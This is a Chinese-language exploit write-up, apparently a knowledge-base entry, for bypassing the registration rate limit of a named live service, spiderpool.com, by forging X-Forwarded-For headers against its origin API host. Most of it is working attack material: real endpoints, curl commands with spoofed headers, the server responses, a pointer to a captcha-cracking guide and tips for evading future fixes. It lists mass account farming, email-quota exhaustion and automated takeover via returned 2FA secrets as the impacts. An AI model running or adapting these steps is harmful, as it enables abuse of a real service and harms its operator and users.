# spiderpool 注册接口按可伪造 X-Forwarded-For 分桶 → 换头即无限批量注册

## 0. 指纹与位置

- 前端：`https://www.spiderpool.com`（SPA，注册/登录共用同一套限次）
- API：`https://api.spiderpool.com`（源站直连信道）
- 注册：`POST /v1/sp/fuser/account/register`，`Content-Type: application/json`
- 限次：失败计数与 `/login` 共用「客户端 IP 10 次 / 2 小时」，客户端 IP 取自可伪造的 `X-Forwarded-For`
- 验证码：tianai-captcha(TAC) 滑块 + 邮件 6 位码，二者均为**真实校验**（本漏洞不是验证码绕过）

## 1. 前置条件

1. `www.spiderpool.com` 与 `api.spiderpool.com` 都可直连 HTTPS。
2. 能通过 TAC 滑块（参考 KB `tianai-captcha-tac-滑块行为验证码破解...`，id 1179），并用
   `/v1/common/sendVerificationCode` 收到真实 6 位邮件码。一次性邮箱 mail.tm 实测可用。
3. 本机有 TUN / fake-IP / 全局代理时：`requests` 用 `trust_env=False`，`curl` 加 `--noproxy '*'`。
   否则代理会追加或覆盖 `X-Forwarded-For`，A/B 结论会失真。
4. 每建一个号准备一个未注册邮箱（成功建号会真实发出验证码邮件，注意配额）。

## 2. 复现步骤

### 2.1 取滑块 + 换 token（www）

```http
POST https://www.spiderpool.com/v1/captcha/getCaptcha HTTP/1.1
Content-Type: application/json

{}
```

```json
{"id":"SLIDER_5c7bb...","captcha":{"type":"SLIDER", "...":"..."}}
```

```http
POST https://www.spiderpool.com/v1/captcha/check HTTP/1.1
Content-Type: application/json

{"id":"SLIDER_5c7bb...","data":"<SDK 生成的拖拽轨迹>"}
```

```json
{"code":200,"data":{"token":"SLIDER_5c7bb4025f8f400aa971e519ab7bfbbf"},"success":true}
```

### 2.2 触发邮件验证码（www）

```http
POST https://www.spiderpool.com/v1/common/sendVerificationCode HTTP/1.1
Content-Type: application/x-www-form-urlencoded

validate=SLIDER_...&captchaId=SLIDER_...&clientType=web&msgContentType=web_register
&email=<可控邮箱>&geetestType=web_register&verifyType=1&sendCodeType=2
```

```json
{"code":"SUCCESS","msg":"Request accepted. If this email address is eligible, a verification code will be sent."}
```

邮件箱收到 6 位码（示例 `268483`）。

### 2.3 在 www 前置确认限次存在（XFF 被前置覆盖，仍是 VALIDATE_LIMIT）

```bash
curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 47.88.13.15' \
  -d '{"registerType":"register_web","email":"<邮箱>","password":"<口令>","captcha":"<6位码>","invitationCode":""}' \
  https://www.spiderpool.com/v1/sp/fuser/account/register
```

```json
{"code":"VALIDATE_LIMIT","msg":"Limit test more than 10 times, two hours later to send again","data":null}
```

### 2.4 同一分钟改打 api 源站 + 新 XFF → 建号成功

```bash
curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 47.88.13.15' \
  -d '{"registerType":"register_web","email":"<新邮箱>","password":"<口令>","captcha":"<6位码>","invitationCode":""}' \
  https://api.spiderpool.com/v1/sp/fuser/account/register
```

```json
{"code":"SUCCESS","msg":null,"data":{
  "loginToken":null,"secondVerifyToken":null,"needSecondVerify":false,
  "googleInfoVo":{"secret":"<新账号 2FA secret>","qrCodes":"iVBORw0KGgo..."}}}
```

### 2.5 换第二个伪造 XFF 重放同体 → Registration failed（反证上一发已建号）

```bash
curl -sS --noproxy '*' \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 203.0.113.9' \
  -d '{"registerType":"register_web","email":"<同一邮箱>","password":"<口令>","captcha":"<6位码>","invitationCode":""}' \
  https://api.spiderpool.com/v1/sp/fuser/account/register
```

```json
{"code":"ERROR","msg":"Registration failed"}
```

之后「新邮箱 + 新 XFF + 直连 api」重复 2.3–2.4，即无限批量注册；亦可持续消耗目标邮件发送配额。

## 3. 判据

三点齐全才算成立：

1. www 前置带 XFF → `VALIDATE_LIMIT`（限次真实存在）；
2. 同一注册体、同一分钟内改打 api 源站并带新 XFF → `code=SUCCESS`，且 `data.googleInfoVo` 有值；
3. 换另一个 XFF 重放同一邮箱 → `Registration failed`（证明第 2 步确实创建了账号）。

补充判定：先用固定 XFF 连发，观察剩余次数/是否触发 `VALIDATE_LIMIT` 递减；再交替两个 XFF，
若恒不触发即确认计数键被 XFF 控制（排除「限次窗口已过期」的误判）。

## 4. 失败常见原因

- **XFF 打在 www 前置上不生效**：前置会重写该头，只能看到固定的 `VALIDATE_LIMIT`。必须直连 `api.spiderpool.com`。
- 本机代理追加/覆盖了 XFF：换多少 IP 都在同一个桶。用 `trust_env=False` / `--noproxy '*'`。
- 邮箱重复或验证码过期 → `Registration failed`；滑块未通过 → captcha 校验失败（先确认验证码链路是真通的）。
- 若 api 侧某天也开始在边缘覆盖 XFF，可尝试其它未被覆盖的源站入口（历史实测源站 A 记录、Host 钉死），但需重新做 A/B 证明。
- 只看到 `VALIDATE_LIMIT` 就下结论「不可绕过」是错的：先确认自己打的是哪个 vhost。

## 5. 影响

- 无限批量注册 / 养号；绕过「10 次/2 小时」的注册与登录公共频控；
- 持续消耗目标邮件发送配额（可作拒绝服务/成本放大）；
- 每个新账号响应还直接回吐 2FA secret 与二维码，便于后续自动化接管新账号。